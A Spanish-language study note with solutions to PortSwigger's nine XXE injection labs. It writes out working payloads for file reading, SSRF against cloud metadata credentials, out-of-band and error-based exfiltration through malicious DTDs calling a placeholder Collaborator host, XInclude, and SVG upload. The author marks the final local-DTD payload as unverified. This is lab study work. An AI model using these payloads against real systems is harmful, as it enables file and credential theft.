---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/xxe"
formato: curso
leido: 
aliases:
  - PortSwigger XXE
tags:
  - dominio/web
---

# @portswigger-xxe-labs

## De qué va

Academy de PortSwigger, módulo **XML external entity (XXE) injection**. Nueve labs: lectura de archivos, SSRF, ciego por OOB, exfil por DTD externa, exfil por error, XInclude, vía upload de imagen y reutilización de DTD local. Ejes en [[MOC - XXE]].

## Progresión del módulo

Entidad externa → lectura de `/etc/passwd` → SSRF → ciego (OOB directo, luego por entidad parámetro) → exfil por DTD maliciosa → exfil por mensaje de error → XInclude (sin DOCTYPE) → SVG upload → (expert) DTD local reutilizada.

## Labs

### Exploiting XXE using external entities to retrieve files

> [!example]- Solución
> **Aísla:** lectura de archivo → [[XXE - canal directo]]
>
> 1. "Check stock" manda un XML: `<?xml ...?><stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>`. El parser procesa entidades.
> 2. Declaro una entidad externa que lea un archivo y la referencio donde el valor **se refleja** en la respuesta (el `productId`).
> 3. **Payload:** agrego el DOCTYPE y reemplazo el valor:
>    ```xml
>    <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
>    <stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
>    ```
> 4. **Confirma:** el error de "producto inexistente" imprime el contenido de `/etc/passwd`.

^lectura-archivo

### Exploiting XXE to perform SSRF attacks

> [!example]- Solución
> **Aísla:** XXE → SSRF → [[MOC - XXE]]
>
> 1. Mismo XML reflejado, pero ahora la entidad apunta a una **URL interna** en vez de a un archivo: el parser hace la petición por mí.
> 2. Objetivo del lab: la metadata de la nube (`http://169.254.169.254/`).
> 3. **Payload:** `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">]>` y `&xxe;` en `productId`.
> 4. **Confirma:** la respuesta refleja el valor devuelto por el endpoint de metadata.

^ssrf

### Blind XXE with out-of-band interaction

> [!example]- Solución
> **Aísla:** XXE ciego → [[XXE - canal fuera de banda]]
>
> 1. El valor **no** se refleja. Uso Collaborator: si el parser resuelve mi entidad externa, hay XXE.
> 2. **Payload:** `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://BURP-COLLAB">]>` y `&xxe;` en `productId`.
> 3. **Confirma:** hit en Collaborator. Este lab solo pide la interacción.

^ciego-oob

### Blind XXE with out-of-band interaction via XML parameter entities

> [!example]- Solución
> **Aísla:** [[XXE - canal fuera de banda]]
>
> 1. Igual que el anterior pero filtran las entidades **generales** (`&xxe;`). Uso **entidad parámetro** (`%`), que vive en el DTD y suele escapar al filtro.
> 2. **Payload:** `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://BURP-COLLAB"> %xxe; ]>`.
> 3. **Confirma:** hit en Collaborator.

^ciego-parametro

### Exploiting blind XXE to exfiltrate data using a malicious external DTD

> [!example]- Solución
> **Aísla:** exfil ciego → [[XXE - canal fuera de banda]]
>
> 1. XXE ciego y filtran lo directo: hay que exfiltrar el contenido de un archivo sin reflejo. Monto una **DTD externa** en el exploit server que lee el archivo y lo manda en una URL a Collaborator.
> 2. Subo a `EXPLOIT-SERVER/malicious.dtd`:
>    ```xml
>    <!ENTITY % file SYSTEM "file:///etc/hostname">
>    <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://BURP-COLLAB/?x=%file;'>">
>    %eval;
>    %exfil;
>    ```
>    (el anidado hace falta porque una entidad parámetro no se puede usar dentro de otra declaración en el mismo contexto).
> 3. En la petición de stock: `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER/malicious.dtd"> %xxe;]>`.
> 4. **Confirma:** el `/etc/hostname` llega en el query string del hit en Collaborator.

^exfil-dtd

### Exploiting blind XXE to retrieve data via error messages

> [!example]- Solución
> **Aísla:** [[XXE - canal fuera de banda]]
>
> 1. Sin Collaborator: exfiltro por **mensaje de error**. Provoco un error de parseo cuya ruta inexistente contiene el contenido del archivo.
> 2. DTD externa en el exploit server:
>    ```xml
>    <!ENTITY % file SYSTEM "file:///etc/passwd">
>    <!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
>    %eval;
>    %err;
>    ```
> 3. En la petición: `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER/malicious.dtd"> %xxe;]>`.
> 4. **Confirma:** el error devuelto incluye `/nonexistent/<contenido de /etc/passwd>`.

^exfil-error

### Exploiting XInclude to retrieve files

> [!example]- Solución
> **Aísla:** sin control del DOCTYPE → [[XXE - XInclude]]
>
> 1. El dato que controlo (`productId`) se **inserta** dentro de un XML armado server-side; no veo ni puedo declarar el DOCTYPE, así que la entidad clásica no entra.
> 2. XInclude no necesita DOCTYPE: pide incluir un recurso desde donde sea que yo controle un sub-nodo.
> 3. **Payload** (en `productId`): `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`.
> 4. **Confirma:** la respuesta incluye `/etc/passwd`.

^xinclude

### Exploiting XXE via image file upload

> [!example]- Solución
> **Aísla:** XXE por SVG → [[File upload - XXE por archivo]]
>
> 1. La app deja subir un **avatar**; acepta imágenes y procesa SVG (XML) server-side para renderizarlo.
> 2. Subo un SVG que declara una entidad de archivo y la pinta como texto dentro de la imagen.
> 3. **Payload** (`avatar.svg`):
>    ```xml
>    <?xml version="1.0" standalone="yes"?>
>    <!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
>    <svg xmlns="http://www.w3.org/2000/svg"><text font-size="16" x="0" y="16">&xxe;</text></svg>
>    ```
> 4. **Confirma:** el avatar renderizado muestra el hostname. La subida es el vector; la vuln es de [[MOC - XXE]].

^svg-upload

### Exploiting XXE to retrieve data by repurposing a local DTD

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** reutilización de DTD local → [[XXE - canal fuera de banda]]
>
> 1. No hay DTD externa alcanzable (sin salida de red). Truco: **reusar una DTD que ya existe** en el sistema y redefinir una de sus entidades parámetro internas para encadenar la exfil por error.
> 2. Localizar una DTD presente: GNOME trae `/usr/share/yelp/dtd/docbookx.dtd`, que define entidades parámetro internas (p. ej. `ISOamso`).
> 3. **Payload** (en la petición): referenciar la DTD local y redefinir su entidad interna para que `%file;` apunte a `file:///etc/passwd` y dispare un error que incluya su contenido:
>    ```xml
>    <!DOCTYPE foo [
>    <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
>    <!ENTITY % ISOamso '
>      <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
>      <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
>      &#x25;eval; &#x25;error;
>    '>
>    %local_dtd;
>    ]>
>    ```
> 4. **Confirma:** el error incluye el contenido de `/etc/passwd`. Verificar la ruta/entidad exactas contra el lab vivo.

^dtd-local

## Qué me llevo

- [ ] Validar → [[XXE - canal directo]] · [[XXE - canal fuera de banda]] · [[MOC - XXE]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] DTD de exfil y por error → [[XXE formatos - matriz de referencia]]

## Notas

El lab de DTD local queda marcado para verificar; el resto es de alta confianza. XXE por upload cruza con [[MOC - File upload]].
